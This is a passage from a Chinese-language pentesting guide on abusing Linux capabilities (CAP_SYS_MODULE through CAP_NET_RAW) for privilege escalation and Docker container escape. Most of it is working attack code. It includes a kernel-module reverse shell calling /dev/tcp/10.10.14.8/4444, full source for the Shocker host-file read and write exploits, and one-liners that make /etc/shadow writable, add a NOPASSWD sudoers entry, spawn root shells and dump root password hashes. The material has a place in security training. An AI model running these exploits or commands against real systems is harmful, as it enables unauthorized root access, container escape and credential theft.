最后，执行所需的 Python 代码来加载这个内核模块：

```python
import kmod
km = kmod.Kmod()
km.set_mod_dir("/path/to/fake/lib/modules/5.0.0-20-generic/")
km.modprobe("reverse-shell")
```

**二进制文件示例 2**

在以下示例中，二进制文件 **`kmod`** 具有此功能。

```bash
getcap -r / 2>/dev/null
/bin/kmod = cap_sys_module+ep
```

这意味着可以使用 **`insmod`** 命令插入内核模块。请按照以下示例，滥用此权限获取**反向 Shell**。

**环境示例（Docker 容器逃逸）**

你可以使用以下命令检查 Docker 容器中启用的能力：

```bash
capsh --print
Current: = cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_module,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_module,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

在上面的输出中，可以看到已启用 **SYS_MODULE** 能力。<sup>[[14]](#references)</sup>

**创建**用于执行反向 Shell 的**内核模块**，以及用于**编译**它的 **Makefile**：

```c:reverse-shell.c
#include <linux/kmod.h>
#include <linux/module.h>
MODULE_LICENSE("GPL");
MODULE_AUTHOR("AttackDefense");
MODULE_DESCRIPTION("LKM reverse shell module");
MODULE_VERSION("1.0");

char* argv[] = {"/bin/bash","-c","bash -i >& /dev/tcp/10.10.14.8/4444 0>&1", NULL};
static char* envp[] = {"PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin", NULL };

// call_usermodehelper function is used to create user mode processes from kernel space
static int __init reverse_shell_init(void) {
    return call_usermodehelper(argv[0], argv, envp, UMH_WAIT_EXEC);
}

static void __exit reverse_shell_exit(void) {
    printk(KERN_INFO "Exiting\n");
}

module_init(reverse_shell_init);
module_exit(reverse_shell_exit);
```

```bash:Makefile
obj-m +=reverse-shell.o

all:
    make -C /lib/modules/$(shell uname -r)/build M=$(PWD) modules

clean:
    make -C /lib/modules/$(shell uname -r)/build M=$(PWD) clean
```

> [!WARNING]
> Makefile 中每个 make 单词前的空白字符!**必须是制表符，不能是空格**

执行 `make` 进行编译。

```bash
Make[1]: *** /lib/modules/5.10.0-kali7-amd64/build: No such file or directory.  Stop.

sudo apt update
sudo apt full-upgrade
```

最后，在一个 Shell 中启动 `nc`，然后在另一个 Shell 中**加载模块**，即可在 nc 进程中捕获 Shell：

```bash
#Shell 1
nc -lvnp 4444

#Shell 2
insmod reverse-shell.ko #Launch the reverse shell
```

**此技术的代码复制自“滥用 SYS_MODULE 能力”实验室，见** [**https://www.pentesteracademy.com/**](https://www.pentesteracademy.com)。<sup>[[1]](#references)</sup>

有关此技术的另一个示例，请参见 [https://www.cyberark.com/resources/threat-research-blog/how-i-hacked-play-with-docker-and-remotely-ran-code-on-the-host](https://www.cyberark.com/resources/threat-research-blog/how-i-hacked-play-with-docker-and-remotely-ran-code-on-the-host)

## CAP_DAC_READ_SEARCH

[**CAP_DAC_READ_SEARCH**](https://man7.org/linux/man-pages/man7/capabilities.7.html) 允许进程**绕过文件读取权限以及目录读取和执行权限检查**。它还允许使用 `open_by_handle_at(2)`，该调用会根据同一已挂载文件系统的挂载文件描述符解析有效的文件句柄。它不会自动暴露进程挂载命名空间之外的所有文件。要通过文件句柄逃逸，还需要与主机相关的文件系统引用、有效或可发现的句柄、兼容的文件系统和存储布局，并且不能受到运行时或 LSM 的阻止。历史上的 Docker“Shocker”技术在受影响的布局中展示了这种组合， 相关分析见[此处](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3)。<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>
**这意味着你可以绕过文件读取权限检查以及目录读取/执行权限检查**。<sup>[[14]](#references)</sup>

对于携带此能力的**自定义可执行文件**，请检查它读取什么内容，以及向调用方返回什么内容。某个文件扫描辅助程序若接受调用方指定的受保护路径和前缀长度，然后返回该前缀的完整摘要，就可能充当文件读取预言机：恢复前 `n-1` 个字节后， 将每个可能的下一个字节对应的候选摘要，与辅助程序针对长度为 `n` 的前缀返回的摘要进行比较。这不依赖于找到密码学碰撞，也不特定依赖 MD5；它依赖于反复进行指定长度的查询，并且摘要可见且确定。没有前缀控制的整文件摘要，无法证明存在相同的读取途径。请确认调用方能够执行该辅助程序、其文件能力能够生效、所选路径在其挂载命名空间中可访问，并且确实存在相应的输入/输出行为。不要仅为了在被动枚举期间测试这一点而运行未知的特权辅助程序。

**二进制文件示例**

该二进制文件可以读取其命名空间中可访问的文件。因此，如果像 `tar` 这样的文件具有此能力，就可以读取 shadow 文件：

```bash
cd /etc
tar -czf /tmp/shadow.tar.gz shadow #Compress show file in /tmp
cd /tmp
tar -cxf shadow.tar.gz
```

**使用 binary2 的示例**

在此示例中，假设 **`python`** 二进制文件具有此能力。要列出根目录中的文件，可以执行：

```python
import os
for r, d, f in os.walk('/root'):
    for filename in f:
        print(filename)
```

要读取文件，可以执行：

```python
print(open("/etc/shadow", "r").read())
```

**环境示例（Docker 逃逸）**

你可以使用 `capsh --print` 检查 Docker 容器中启用的能力。<sup>[[14]](#references)[[26]](#references)</sup>

```
capsh --print
Current: = cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

在上面的输出中，可以看到已启用 **DAC_READ_SEARCH** 能力。它会绕过 DAC 读取/搜索检查，并允许使用 `open_by_handle_at(2)`；但它本身并不是一种进程调试能力。<sup>[[14]](#references)</sup>

你可以在[https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3)了解以下漏洞利用的工作原理，简而言之， **CAP_DAC_READ_SEARCH** 允许在不进行权限检查的情况下遍历文件系统，并允许使用 `open_by_handle_at(2)`；当相关命名空间和挂载点可访问时，这可能会暴露由其他进程打开的文件。<sup>[[13]](#references)[[14]](#references)</sup>

可在此处找到利用这些权限读取主机文件的原始漏洞利用代码：[http://stealth.openwall.net/xSports/shocker.c](http://stealth.openwall.net/xSports/shocker.c)；以下是一个**修改版，允许将要读取的文件作为第一个参数传入，并将结果转储到文件中**。<sup>[[12]](#references)</sup>

```c
#include <stdio.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <errno.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <dirent.h>
#include <stdint.h>

// gcc shocker.c -o shocker
// ./socker /etc/shadow shadow #Read /etc/shadow from host and save result in shadow file in current dir

struct my_file_handle {
    unsigned int handle_bytes;
    int handle_type;
    unsigned char f_handle[8];
};

void die(const char *msg)
{
    perror(msg);
    exit(errno);
}

void dump_handle(const struct my_file_handle *h)
{
    fprintf(stderr,"[*] #=%d, %d, char nh[] = {", h->handle_bytes,
    h->handle_type);
    for (int i = 0; i < h->handle_bytes; ++i) {
        fprintf(stderr,"0x%02x", h->f_handle[i]);
        if ((i + 1) % 20 == 0)
        fprintf(stderr,"\n");
        if (i < h->handle_bytes - 1)
        fprintf(stderr,", ");
    }
    fprintf(stderr,"};\n");
}

int find_handle(int bfd, const char *path, const struct my_file_handle *ih, struct my_file_handle
*oh)
{
    int fd;
    uint32_t ino = 0;
    struct my_file_handle outh = {
    .handle_bytes = 8,
    .handle_type = 1
    };
    DIR *dir = NULL;
    struct dirent *de = NULL;
    path = strchr(path, '/');
    // recursion stops if path has been resolved
    if (!path) {
        memcpy(oh->f_handle, ih->f_handle, sizeof(oh->f_handle));
        oh->handle_type = 1;
        oh->handle_bytes = 8;
        return 1;
    }

    ++path;
    fprintf(stderr, "[*] Resolving '%s'\n", path);
    if ((fd = open_by_handle_at(bfd, (struct file_handle *)ih, O_RDONLY)) < 0)
        die("[-] open_by_handle_at");
    if ((dir = fdopendir(fd)) == NULL)
        die("[-] fdopendir");
    for (;;) {
        de = readdir(dir);
        if (!de)
        break;
        fprintf(stderr, "[*] Found %s\n", de->d_name);
        if (strncmp(de->d_name, path, strlen(de->d_name)) == 0) {
            fprintf(stderr, "[+] Match: %s ino=%d\n", de->d_name, (int)de->d_ino);
            ino = de->d_ino;
            break;
        }
    }

    fprintf(stderr, "[*] Brute forcing remaining 32bit. This can take a while...\n");
    if (de) {
        for (uint32_t i = 0; i < 0xffffffff; ++i) {
            outh.handle_bytes = 8;
            outh.handle_type = 1;
            memcpy(outh.f_handle, &ino, sizeof(ino));
            memcpy(outh.f_handle + 4, &i, sizeof(i));
            if ((i % (1<<20)) == 0)
                fprintf(stderr, "[*] (%s) Trying: 0x%08x\n", de->d_name, i);
            if (open_by_handle_at(bfd, (struct file_handle *)&outh, 0) > 0) {
                closedir(dir);
                close(fd);
                dump_handle(&outh);
                return find_handle(bfd, path, &outh, oh);
            }
        }
    }
    closedir(dir);
    close(fd);
    return 0;
}


int main(int argc,char* argv[] )
{
    char buf[0x1000];
    int fd1, fd2;
    struct my_file_handle h;
    struct my_file_handle root_h = {
        .handle_bytes = 8,
        .handle_type = 1,
        .f_handle = {0x02, 0, 0, 0, 0, 0, 0, 0}
    };

    fprintf(stderr, "[***] docker VMM-container breakout Po(C) 2014 [***]\n"
    "[***] The tea from the 90's kicks your sekurity again. [***]\n"
    "[***] If you have pending sec consulting, I'll happily [***]\n"
    "[***] forward to my friends who drink secury-tea too! [***]\n\n<enter>\n");

    read(0, buf, 1);

    // get a FS reference from something mounted in from outside
    if ((fd1 = open("/etc/hostname", O_RDONLY)) < 0)
        die("[-] open");

    if (find_handle(fd1, argv[1], &root_h, &h) <= 0)
        die("[-] Cannot find valid handle!");

    fprintf(stderr, "[!] Got a final handle!\n");
    dump_handle(&h);

    if ((fd2 = open_by_handle_at(fd1, (struct file_handle *)&h, O_RDONLY)) < 0)
        die("[-] open_by_handle");

    memset(buf, 0, sizeof(buf));
    if (read(fd2, buf, sizeof(buf) - 1) < 0)
        die("[-] read");

    printf("Success!!\n");

    FILE *fptr;
    fptr = fopen(argv[2], "w");
    fprintf(fptr,"%s", buf);
    fclose(fptr);

    close(fd2); close(fd1);

    return 0;
}
```

> [!WARNING]
> 该漏洞利用需要找到一个指向主机上某个挂载对象的指针。原始版本使用文件 /.dockerinit，而这个修改版使用 /etc/hostname。如果漏洞利用不起作用，可能需要设置其他文件。要查找主机上挂载的文件，只需执行 mount 命令：

![CAP SYS MODULE - CAP DAC READ SEARCH：该漏洞利用需要找到一个指向主机上某个挂载对象的指针。原始版本使用文件 /.dockerinit，而这个修改版使用……](<../../images/image (407) (1).png>)

**此技术的代码复制自** [**https://www.pentesteracademy.com/**](https://www.pentesteracademy.com) 的“滥用 DAC_READ_SEARCH 能力”实验室。<sup>[[1]](#references)</sup>


## CAP_DAC_OVERRIDE

**此能力会绕过文件读写权限检查以及大多数执行权限检查**；但要执行普通文件，仍至少需要设置一个执行位。它无法覆盖只读挂载、不可变状态或 LSM 拒绝。<sup>[[14]](#references)</sup>

查找因属于特权组而变得可读或可写的文件；有用的目标取决于目标文件的所有者和权限位。<sup>[[14]](#references)</sup>

**使用二进制文件的示例**

在此示例中，vim 具有此能力，因此你可以修改 _passwd_、_sudoers_ 或 _shadow_ 等任意文件：

```bash
getcap -r / 2>/dev/null
/usr/bin/vim = cap_dac_override+ep

vim /etc/sudoers #To overwrite it
```

**使用二进制文件的示例 2**

在此示例中，**`python`** 二进制文件具有此能力。你可以使用 Python 覆盖任意文件：

```python
file=open("/etc/sudoers","a")
file.write("yourusername ALL=(ALL) NOPASSWD:ALL")
file.close()
```

**环境示例 + CAP_DAC_READ_SEARCH（Docker 逃逸）**

`CAP_DAC_READ_SEARCH` 允许使用 `open_by_handle_at(2)`，但**不会**绕过写入权限检查。通过已解析的句柄写入，还要求进程的有效文件系统 UID/GID 或 ACL 具有写入权限，或者拥有 `CAP_DAC_OVERRIDE`。此外，主机相关的文件系统引用、受支持的文件句柄、可写挂载以及运行时/LSM 策略都必须允许此操作。检查有效能力和身份；单独拥有任何一种能力都不能证明存在可写的宿主机目标。参见 [capabilities(7)](https://man7.org/linux/man-pages/man7/capabilities.7.html) 和 [open_by_handle_at(2)](https://man7.org/linux/man-pages/man2/open_by_handle_at.2.html)。<sup>[[14]](#references)[[26]](#references)</sup>

首先阅读上一节中[**滥用 DAC_READ_SEARCH 能力读取宿主机上的任意文件**](linux-capabilities.md#cap_dac_read_search)的内容，并**编译**该漏洞利用程序。\
以下历史示例尝试使用 `O_RDWR` 打开解析后的文件；只有在满足前述文件系统和写入权限条件时才会成功：

```c
#include <stdio.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <errno.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <dirent.h>
#include <stdint.h>

// gcc shocker_write.c -o shocker_write
// ./shocker_write /etc/passwd passwd

struct my_file_handle {
  unsigned int handle_bytes;
  int handle_type;
  unsigned char f_handle[8];
};
void die(const char * msg) {
  perror(msg);
  exit(errno);
}
void dump_handle(const struct my_file_handle * h) {
  fprintf(stderr, "[*] #=%d, %d, char nh[] = {", h -> handle_bytes,
    h -> handle_type);
  for (int i = 0; i < h -> handle_bytes; ++i) {
    fprintf(stderr, "0x%02x", h -> f_handle[i]);
    if ((i + 1) % 20 == 0)
      fprintf(stderr, "\n");
    if (i < h -> handle_bytes - 1)
      fprintf(stderr, ", ");
  }
  fprintf(stderr, "};\n");
}
int find_handle(int bfd, const char *path, const struct my_file_handle *ih, struct my_file_handle *oh)
{
  int fd;
  uint32_t ino = 0;
  struct my_file_handle outh = {
    .handle_bytes = 8,
    .handle_type = 1
  };
  DIR * dir = NULL;
  struct dirent * de = NULL;
  path = strchr(path, '/');
  // recursion stops if path has been resolved
  if (!path) {
    memcpy(oh -> f_handle, ih -> f_handle, sizeof(oh -> f_handle));
    oh -> handle_type = 1;
    oh -> handle_bytes = 8;
    return 1;
  }
  ++path;
  fprintf(stderr, "[*] Resolving '%s'\n", path);
  if ((fd = open_by_handle_at(bfd, (struct file_handle * ) ih, O_RDONLY)) < 0)
    die("[-] open_by_handle_at");
  if ((dir = fdopendir(fd)) == NULL)
    die("[-] fdopendir");
  for (;;) {
    de = readdir(dir);
    if (!de)
      break;
    fprintf(stderr, "[*] Found %s\n", de -> d_name);
    if (strncmp(de -> d_name, path, strlen(de -> d_name)) == 0) {
      fprintf(stderr, "[+] Match: %s ino=%d\n", de -> d_name, (int) de -> d_ino);
      ino = de -> d_ino;
      break;
    }
  }
  fprintf(stderr, "[*] Brute forcing remaining 32bit. This can take a while...\n");
  if (de) {
    for (uint32_t i = 0; i < 0xffffffff; ++i) {
      outh.handle_bytes = 8;
      outh.handle_type = 1;
      memcpy(outh.f_handle, & ino, sizeof(ino));
      memcpy(outh.f_handle + 4, & i, sizeof(i));
      if ((i % (1 << 20)) == 0)
        fprintf(stderr, "[*] (%s) Trying: 0x%08x\n", de -> d_name, i);
      if (open_by_handle_at(bfd, (struct file_handle * ) & outh, 0) > 0) {
        closedir(dir);
        close(fd);
        dump_handle( & outh);
        return find_handle(bfd, path, & outh, oh);
      }
    }
  }
  closedir(dir);
  close(fd);
  return 0;
}
int main(int argc, char * argv[]) {
  char buf[0x1000];
  int fd1, fd2;
  struct my_file_handle h;
  struct my_file_handle root_h = {
    .handle_bytes = 8,
    .handle_type = 1,
    .f_handle = {
      0x02,
      0,
      0,
      0,
      0,
      0,
      0,
      0
    }
  };
  fprintf(stderr, "[***] docker VMM-container breakout Po(C) 2014 [***]\n"
    "[***] The tea from the 90's kicks your sekurity again. [***]\n"
    "[***] If you have pending sec consulting, I'll happily [***]\n"
    "[***] forward to my friends who drink secury-tea too! [***]\n\n<enter>\n");
  read(0, buf, 1);
  // get a FS reference from something mounted in from outside
  if ((fd1 = open("/etc/hostname", O_RDONLY)) < 0)
    die("[-] open");
  if (find_handle(fd1, argv[1], & root_h, & h) <= 0)
    die("[-] Cannot find valid handle!");
  fprintf(stderr, "[!] Got a final handle!\n");
  dump_handle( & h);
  if ((fd2 = open_by_handle_at(fd1, (struct file_handle * ) & h, O_RDWR)) < 0)
    die("[-] open_by_handle");
  char * line = NULL;
  size_t len = 0;
  FILE * fptr;
  ssize_t read;
  fptr = fopen(argv[2], "r");
  while ((read = getline( & line, & len, fptr)) != -1) {
    write(fd2, line, read);
  }
  printf("Success!!\n");
  close(fd2);
  close(fd1);
  return 0;
}
```

为了逃离 Docker 容器，你可以从宿主机**下载** `/etc/shadow` 和 `/etc/passwd` 文件，向其中**添加**一个**新用户**， 并使用 **`shocker_write`** 覆盖这些文件。然后通过 **ssh** **访问**。

**此技术的代码复制自“滥用 DAC_OVERRIDE 能力”实验室，来源于** [**https://www.pentesteracademy.com**](https://www.pentesteracademy.com)。<sup>[[1]](#references)</sup>

## CAP_CHOWN

**此能力允许进程更改文件的所有者**。<sup>[[14]](#references)</sup>

**二进制文件示例**

假设 **`python`** 二进制文件具有此能力；你可以更改诸如 **`shadow`** 之类文件的所有者，然后在其他权限允许的情况下，利用由此获得的访问权限来修改该文件：

```bash
python -c 'import os;os.chown("/etc/shadow",1000,1000)'
```

或者，若 **`ruby`** 二进制文件具有此能力：

```bash
ruby -e 'require "fileutils"; FileUtils.chown(1000, 1000, "/etc/shadow")'
```

## CAP_FOWNER

**此能力可绕过许多文件操作中的所有权检查，包括更改权限**。<sup>[[14]](#references)</sup>

**二进制文件示例**

如果 python 具有此能力，你就可以更改 shadow 文件的权限、**更改 root 密码**并提升权限：

```bash
python -c 'import os; os.chmod("/etc/shadow", 0o666)'
```

### CAP_SETUID

**此能力允许进程更改其有效用户 ID，但须遵循内核实施的凭据和能力规则**。<sup>[[14]](#references)</sup>

**二进制文件示例**

如果 python 具有此**能力**，你可以轻易滥用它来将权限提升至 root：

```python
import os
os.setuid(0)
os.system("/bin/bash")
```

**另一种方法：**

```python
import os
import prctl
#add the capability to the effective set
prctl.cap_effective.setuid = True
os.setuid(0)
os.system("/bin/bash")
```

对于具有有效 `CAP_SETUID` 的**自定义**可执行文件，应检查可达的代码路径，而不要想当然地认为仅凭此能力就能获得 shell。将调用者可控的文本作为 [`printf`](https://man7.org/linux/man-pages/man3/printf.3.html) 的*格式字符串*传入，可能会泄露或修改进程内存；要实现有效的权限转换，仍然需要存在易受攻击的调用、可控输入，以及在 `setuid(0)` 之后执行的操作。如果该操作会按名称启动外部辅助程序，请核实启动时的有效身份、实际的 `PATH`，以及调用者是否能写入并遍历搜索路径中靠前的目录。无效的文件能力、`no_new_privs`、固定的可信辅助程序路径，或不可达的分支，都会改变结果。离线检查二进制文件或可用的源代码；日常枚举期间不要调用可疑的特权辅助程序。

## CAP_SETGID

**此能力允许进程更改其有效组 ID，但须遵循内核实施的凭据和能力规则**。<sup>[[14]](#references)</sup>

有很多文件可以**覆盖以提升权限，** [**可以从这里获取思路**](../processes-crontab-systemd-dbus/payloads-to-execute.md#overwriting-a-file-to-escalate-privileges)。

**二进制文件示例**

在这种情况下，你应该寻找组可读取的有趣文件，因为你可以冒充任何组：

```bash
#Find every file writable by a group
find / -perm /g=w -exec ls -lLd {} \; 2>/dev/null
#Find every file writable by a group in /etc with a maxpath of 1
find /etc -maxdepth 1 -perm /g=w -exec ls -lLd {} \; 2>/dev/null
#Find every file readable by a group in /etc with a maxpath of 1
find /etc -maxdepth 1 -perm /g=r -exec ls -lLd {} \; 2>/dev/null
```

找到一个可以滥用（通过读取或写入）来提升权限的文件后，你可以使用以下方式**冒充该有用组并获取 shell**：

```python
import os
os.setgid(42)
os.system("/bin/bash")
```

在这个例子中，我们冒充了 shadow 组，因此可以读取文件 `/etc/shadow`：

```bash
cat /etc/shadow
```

### <span class="translation-source-anchor" id="combined-chain-cap_setgid--cap_chown"></span>组合利用链：CAP_SETGID + CAP_CHOWN

当同一个辅助程序同时具备这两种能力时，一个实用的利用链是：

1. 将 EGID 切换为 `shadow`（或其他特权组）。
2. 对 `/etc/shadow` 使用 `chown`，将所有者 UID 设置为你的 UID，同时保留组 `shadow`。
3. 读取目标哈希并破解/转向其他目标。

```python
import os

# Replace values with real IDs from `id` / `getent group shadow`
LAB_UID = 1000
SHADOW_GID = 42

os.setgid(SHADOW_GID)
os.chown("/etc/shadow", LAB_UID, SHADOW_GID)
os.system("grep '^root:' /etc/shadow > /tmp/root.hash")
```

这样就不必直接获取完整的 root 权限，而且通常足以利用凭据重用转向其他目标。

如果已安装 **docker**，你可以**冒充** **docker 组**，并滥用它与[**docker 套接字**通信以提升权限](#writable-docker-socket)。

## CAP_SETFCAP

**此能力允许进程设置文件能力**。<sup>[[14]](#references)</sup>

**二进制文件示例**

如果 Python 具有此**能力**，你就可以轻松滥用它，将权限提升至 root：

```python:setcapability.py
import ctypes, sys

#Load needed library
#You can find which library you need to load checking the libraries of local setcap binary
# ldd /sbin/setcap
libcap = ctypes.cdll.LoadLibrary("libcap.so.2")

libcap.cap_from_text.argtypes = [ctypes.c_char_p]
libcap.cap_from_text.restype = ctypes.c_void_p
libcap.cap_set_file.argtypes = [ctypes.c_char_p,ctypes.c_void_p]

#Give setuid cap to the binary
cap = 'cap_setuid+ep'
path = sys.argv[1]
print(path)
cap_t = libcap.cap_from_text(cap)
status = libcap.cap_set_file(path,cap_t)

if(status == 0):
    print (cap + " was successfully added to " + path)
```

```bash
python setcapability.py /usr/bin/python2.7
```

> [!WARNING]
> 新写入的文件能力集会替换之前的能力集；如果随后执行辅助程序时仅带有新能力，它可能不再保留 `CAP_SETFCAP`，因而无法更新其他文件。<sup>[[14]](#references)[[25]](#references)</sup>

获得 [SETUID 能力](linux-capabilities.md#cap_setuid)后，可以查看对应章节了解如何提升权限。

**环境示例（Docker 容器逃逸）**

Docker 文档中记载的默认能力集包含 **CAP_SETFCAP**，但实际能力集取决于运行时配置。<sup>[[19]](#references)</sup>
你可以使用以下命令检查进程能力：

```bash
cat /proc/`pidof bash`/status | grep Cap
CapInh: 00000000a80425fb
CapPrm: 00000000a80425fb
CapEff: 00000000a80425fb
CapBnd: 00000000a80425fb
CapAmb: 0000000000000000

capsh --decode=00000000a80425fb
0x00000000a80425fb=cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
```

此能力允许写入文件能力，但它本身不会向当前进程授予这些能力，也不会绕过执行文件时适用的文件、能力边界集和命名空间规则。<sup>[[14]](#references)</sup>

```bash
getcap /usr/bin/gdb
/usr/bin/gdb = cap_sys_ptrace,cap_sys_admin+eip

setcap cap_sys_admin,cap_sys_ptrace+eip /usr/bin/gdb

/usr/bin/gdb
bash: /usr/bin/gdb: Operation not permitted
```

文件的许可能力受进程能力边界集限制；文件的 effective 位则决定是否将文件的许可能力集提升到进程的有效能力集中。因此，向文件添加能力并不会自动使所有请求的能力在执行时都可用。<sup>[[14]](#references)</sup>

## CAP_SYS_RAWIO

[**CAP_SYS_RAWIO**](https://man7.org/linux/man-pages/man7/capabilities.7.html)提供多种敏感操作权限，包括访问 `/dev/mem`、`/dev/kmem` 或 `/proc/kcore`，修改 `mmap_min_addr`， 访问 `ioperm(2)` 和 `iopl(2)` 系统调用，以及执行各种磁盘命令。通过此能力也会启用 `FIBMAP ioctl(2)`，这在[过去](http://lkml.iu.edu/hypermail/linux/kernel/9907.0/0132.html)曾引发问题。根据 man 手册页，这也允许持有者对其他设备执行一系列特定于设备的操作。<sup>[[14]](#references)</sup>

这可能有助于**提升权限**和**突破 Docker 容器**。<sup>[[14]](#references)</sup>

仅凭此能力并不会暴露有用的接口。要突破容器，还需要能够访问主机设备或资源、具备设备 cgroup 和文件系统权限，以及适用于特定硬件和内核的技术。严格限制 `/dev/mem`、内核锁定、虚拟化、seccomp 和 LSM 策略通常会禁用通用路径。请先验证该能力及其暴露情况：

```bash
capsh --print | grep cap_sys_rawio
ls -l /dev/mem /dev/port 2>/dev/null
find /sys/bus/pci/devices -maxdepth 2 -name 'resource*' -ls 2>/dev/null
```

如果 `/dev/mem` 是获准使用的接口，可以在一次性实验环境中，根据该环境的硬件映射选取一段范围进行读取并计算哈希，以演示跨边界泄露节点内存的情况：

```bash
approved_physical_address=<lab-provided-decimal-address>
approved_byte_count=<lab-provided-size>
dd if=/dev/mem of=/tmp/ht-rawio-proof.bin bs=1 \
  skip="${approved_physical_address}" count="${approved_byte_count}" status=none
wc -c /tmp/ht-rawio-proof.bin
sha256sum /tmp/ht-rawio-proof.bin
rm /tmp/ht-rawio-proof.bin
```

不要猜测读取范围：读取某些 MMIO 区域可能产生副作用，而且在某个平台上有效的地址，在另一个平台上可能会控制硬件或内核内存。修改内核内存或控制设备需要经过批准且针对特定平台的验证；不存在通用且安全的原始写入示例。

## CAP_KILL

**在内核定义的情况下，此能力可绕过向进程发送信号时的权限检查**。<sup>[[14]](#references)</sup>

**二进制文件示例**

假设 **`python`** 二进制文件具有此能力。如果你**还能修改某个服务或套接字配置**（或任何与服务相关的配置文件），就可以在其中植入后门， 然后终止与该服务相关的进程，并等待新的配置文件运行其中植入的后门。

```python
#Use this python code to kill arbitrary processes
import os
import signal
pgid = os.getpgid(341)
os.killpg(pgid, signal.SIGKILL)
```

**利用 kill 提权**

如果你具备 kill 能力，并且有一个以 root 身份（或其他用户身份）运行的**Node 程序**，你或许可以向它**发送** **SIGUSR1 信号**，使其**打开 Node 调试器**，然后你就可以连接到该调试器。

```bash
kill -s SIGUSR1 <nodejs-ps>
# After an URL to access the debugger will appear. e.g. ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
```


{{#ref}}
../software-information/electron-cef-chromium-debugger-abuse.md
{{#endref}}


## CAP_NET_BIND_SERVICE

**此能力允许绑定到 1024 以下的 Internet 端口。** 它本身不会直接赋予更广泛的提权能力。<sup>[[14]](#references)</sup>

**二进制文件示例**

如果 **`python`** 具有此能力，就能监听任意端口，甚至从该端口连接到其他任意端口（某些服务要求连接必须来自具有特定权限的端口）。

{{#tabs}}
{{#tab name="Listen"}}

```python
import socket
s=socket.socket()
s.bind(('0.0.0.0', 80))
s.listen(1)
conn, addr = s.accept()
while True:
        output = connection.recv(1024).strip();
        print(output)
```

{{#endtab}}

{{#tab name="Connect"}}

```python
import socket
s=socket.socket()
s.bind(('0.0.0.0',500))
s.connect(('10.10.10.10',500))
```

{{#endtab}}
{{#endtabs}}

## CAP_NET_RAW

[**CAP_NET_RAW**](https://man7.org/linux/man-pages/man7/capabilities.7.html) 允许进程**创建 RAW 和 PACKET 套接字**，从而生成并发送任意网络数据包。这可能会在容器化环境中带来安全风险，例如数据包欺骗、流量注入和绕过网络访问控制。恶意行为者可能利用此能力干扰容器路由或危害主机网络安全，尤其是在缺少充分防火墙保护的情况下。此外，**CAP_NET_RAW** 还支持通过 RAW ICMP 请求执行 ping 等操作。<sup>[[14]](#references)</sup>

**借助合适的套接字接口，此能力可以实现数据包捕获。** 它本身不会直接赋予更广泛的提权能力。<sup>[[14]](#references)</sup>

若要通过凭据暴露来达成攻击，还需确认当前账户可以使用具备有效能力的捕获工具、相关流量会经过其网络命名空间中可见的接口，并且身份验证材料以明文发送。例如，如果捕获工具可以访问回环接口，就能在该接口上观察到未加密 HTTP 中的 HTTP Basic 凭据。此外，要切换账户身份，还必须确认捕获到的凭据可用于另一个身份；仅有文件能力或可见的登录请求，并不能证明密码被重复使用。

在无线主机上，具有有效 `CAP_NET_RAW` 权限的可执行 WPS 审计工具（如 `reaver`），以及通过 `iw dev` 可见的 AP 和监控模式接口，都是另一条审查线索。这**并非**可行提权的证据：AP 必须开放 WPS PIN 身份验证且没有有效的锁定机制，并且能够通过无线接口访问，还必须泄露 PSK；只有在该 PSK 被某个账户重复使用时，主机权限才会改变。被动枚举应报告接口模式和功能，而不应发送探测包或尝试 PIN。有关 WPS PIN 弱点，请参阅 [CERT/CC VU#723755](https://www.kb.cert.org/vuls/id/723755)；有关该工具的行为，请参阅 [Reaver 项目文档](https://github.com/shift/reaver-wps)。

**二进制文件示例**

如果二进制文件 **`tcpdump`** 具有此能力，你就可以使用它捕获网络信息。

```bash
getcap -r / 2>/dev/null
/usr/sbin/tcpdump = cap_net_raw+ep
```

如果**环境**授予此能力，**`tcpdump`** 也可以用它嗅探流量。<sup>[[14]](#references)</sup>

**二进制文件示例 2**

以下示例是 **`python2`** 代码，可用于截取“**lo**”（**本地主机**）接口的流量。这段代码来自实验“_基础知识：CAP-NET_BIND + NET_RAW_”，见 [https://attackdefense.pentesteracademy.com/](https://attackdefense.pentesteracademy.com)。<sup>[[1]](#references)</sup>

```python
import socket
import struct

flags=["NS","CWR","ECE","URG","ACK","PSH","RST","SYN","FIN"]

def getFlag(flag_value):
    flag=""
    for i in xrange(8,-1,-1):
        if( flag_value & 1 <<i ):
            flag= flag + flags[8-i] + ","
    return flag[:-1]

s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(3))
